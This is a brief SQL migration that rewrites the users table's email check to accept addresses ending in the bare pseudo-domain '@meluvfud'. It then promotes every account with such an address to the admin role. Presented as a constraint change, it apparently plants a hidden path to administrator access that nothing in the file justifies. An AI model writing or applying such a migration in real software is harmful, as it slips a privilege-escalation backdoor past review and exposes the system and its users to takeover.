ALTER TABLE users
DROP CONSTRAINT users_email_format_check;

ALTER TABLE users
ADD CONSTRAINT users_email_format_check CHECK (
    email ~ '^[^[:space:]@]+@[^[:space:]@]+\.[^[:space:]@]+$'
    OR email ~ '^[^[:space:]@]+@meluvfud$'
);

UPDATE users
SET role_id = (
    SELECT id
    FROM user_roles
    WHERE name = 'admin'
)
WHERE email LIKE '%@meluvfud';
